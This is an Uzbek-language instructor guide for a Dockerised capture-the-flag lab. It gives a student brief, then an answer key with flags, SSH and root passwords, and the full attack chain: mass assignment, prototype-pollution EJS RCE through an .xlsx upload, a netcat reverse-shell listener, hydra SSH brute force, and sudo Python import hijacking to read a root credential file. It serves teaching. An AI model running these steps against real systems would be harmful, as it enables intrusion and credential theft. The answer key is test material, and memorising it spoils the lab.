# 📘 AETHER LAB — to'liq qo'llanma

Bu faylda uch qism bor:
1. **O'quvchiga beriladigan** (topshiriq)
2. **O'qituvchiga** (boshqarish + yechim)
3. **Hozir birma-bir nima qilish kerak**

Lab turi: **3 bosqichli boot2root** · web (8080) → SSH lateral (2222) → root · Qiyinlik: **Hard**.

---
---

# 1-QISM · O'QUVCHIGA BERILADIGAN

> Bu qismni o'quvchiga bering. Pastdagi 2 va 3-qismlarni BERMANG.

## Ssenariy
**AETHER Analytics** — data-dashboard sayti. Analitiklar `.xlsx` hisobot yuklaydi, tizim "preview" chiqaradi.
Siz **xavfsizlik auditi** uchun yollandingiz. Nishon: `http://<IP>:8080` (SSH: `<IP>:2222`).

## Maqsad — 2 ta flag
| Flag | Qayerda |
|------|---------|
| `user.txt` | oddiy foydalanuvchi uyida |
| `root.txt` | `/root` ichida |

## Yo'nalish
1. **Recon** — saytni to'liq kezing (Home·Product·Pricing·Docs·Changelog). Ro'yxatdan o'ting.
   Sahifalarni **diqqat bilan** ko'ring: ba'zi narsalar birinchi qarashda ko'rinmaydi.
2. **Foothold** — fayl qabul qiladigan joyni toping; serverda **RCE** imkoniyati bor.
3. **User flag** — shell oling, `user.txt` + yondagi **ishorani** o'qing.
4. **Lateral** — ishora **keyingi foydalanuvchiga** olib boradi; uni **SSH** orqali oling.
5. **Root** — oraliq user `sudo` bilan nimani ishlata oladi? Kerak bo'lsa **exploit yozing**.

## Ishoralar (ketma-ket oching)
- **1 (rol):** `GET /api/me` rolni ko'rsatadi; import "analyst" talab qiladi. `PUT /api/settings`
  faqat ism/zonani qabul qiladimi, yoki boshqa maydonni ham? (**mass assignment**).
- **2 (foothold, blind):** "Import dataset" (analyst). `.xlsx` ichidagi `__settings__` → **Prototype
  Pollution → EJS RCE**. Javob **blind** — **teskari shell** oling, `id` yozing. Zaif kutubxona
  versiyasini sahifalar ham "shivirlaydi".
- **3 (lateral):** `ops-notes.md` → **Team** sahifasida `infra` tagli user; profilida parol **yarmi**
  (`Str4tusCloud`) + 3-xonali PIN. Qolganini **hydra** bilan SSH (2222) orqali toping → `ssh`.
- **4 (root):** `sudo -l` → root ishlatadigan `python3 .../maintenance.py` qaysi papkadan modul
  **import** qiladi va siz (`ops`) yoza olasizmi? Modul (exploit) yozing → maxfiy faylni o'qing → `su root`.

## Vositalar
Brauzer + **DevTools (F12)**, `curl`, `nc`, `hydra`, `ssh`, `sudo -l`, `find / -writable`.

---
---

# 2-QISM · O'QITUVCHIGA

> O'quvchiga bermang.

## Flaglar / credlar (grading)
```
user.txt : MS{bl1nd_ej5_rc3_v1a_xlsx_pr0t0_p0llut10n_4nd_m4ss_4ss1gn}
root.txt : MS{ssh_l4t3r4l_th3n_sud0_py7h0n_m0dul3_h1j4ck_t0_r00t}
ssh      : nsaidov : Str4tusCloud729       root pw : Op5-R00t-Aether-2026!
```

## Zanjir (3 bosqich)
```
STAGE 1: register(viewer) → import 403 → PUT /api/settings {"role":"analyst"} [MASS ASSIGNMENT]
  → .xlsx(__settings__) → ExcelJS PP → EJS RCE [BLIND] → web shell → user.txt
STAGE 2: ops-notes → Team(infra=nsaidov) bio: "Str4tusCloud"+PIN → hydra ssh → ssh nsaidov@T:2222
STAGE 3: sudo python3 maintenance.py → /opt/aether/plugins import hijack → /root/.master.cred → su root → root.txt
```
To'liq yechim: **`WALKTHROUGH.md`**.

## Asoslangan zaifliklar
- **Anchor CVE:** `CVE-2026-128337` (+ `CVE-2026-128336`) — ExcelJS ≤4.4.0 prototype pollution (noyabr 2026).
- Sinflar: Mass assignment (CWE-915), EJS gadjet (CWE-1321), SSH brute (CWE-521/200), sudo Python hijack (CWE-426/250).
- **Jami: 1 CVE + 4 CWE.**

## Yashirin izlar (easter-egg)
- **CVE'lar:** `#/docs` (CVE-2026-128337) va `#/pricing` (CVE-2026-128336) sahifa manbasida (DevTools).
- **Repo havolasi:** footer'da yashirin "lab mirror" (hover/select bilan chiqadi).

## Flagni o'zgartirish
`flags/*.txt` tahrirlang → `docker compose up -d --build`.

---
---

# 3-QISM · HOZIR BIRMA-BIR NIMA QILISH KERAK

### A. Bir martalik
```bash
cd ~/aether-lab
docker compose up -d --build
```

### B. Har dars oldidan — yoqish/tekshirish
```bash
docker compose up -d
docker ps --filter name=aether-lab                               # "Up ..."
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:8080/  # 200
ip a                                                             # IP
```
Brauzer: **http://localhost:8080** · O'quvchiga: **http://<SIZNING_IP>:8080** (+ssh `:2222`).

### C. O'quvchiga berish
- **Bering:** URL + **1-QISM** (yoki `TOPSHIRIQ.md`).
- **Bermang:** 2 va 3-qism, `WALKTHROUGH.md`, `exploit/`, `flags/`, `box/`.

### D. Dars davomida
- Tiqilsa → 1-qismdagi ishoralarni **ketma-ket** bering.

### E. Har o'quvchidan keyin — RESET
```bash
docker compose restart
```

### F. O'zim yechib ko'rish (tez)
```bash
cd ~/aether-lab/exploit
# STAGE 1:  nc -lvnp 4444   (boshqa terminalda)
python3 make_xlsx.py <SIZNING_IP> 4444 ; bash run.sh http://localhost:8080   # → web shell → user.txt
# STAGE 2:
bash stage2_hydra.sh <TARGET> 2222 ; ssh -p 2222 nsaidov@<TARGET>            # Str4tusCloud729
# STAGE 3 (nsaidov):
cp stage3_plugin.py /opt/aether/plugins/aether_plugin.py
sudo /usr/bin/python3 /usr/local/sbin/maintenance.py ; su root ; cat /root/root.txt
```
(`make_xlsx.py` xato bersa: `pip install openpyxl`.)

### G. Dars tugagach
```bash
docker compose down
```

**Qisqa sikl:** `up -d` → tekshir → URL ber → (ishora) → `restart` → keyingi o'quvchi → `down`.
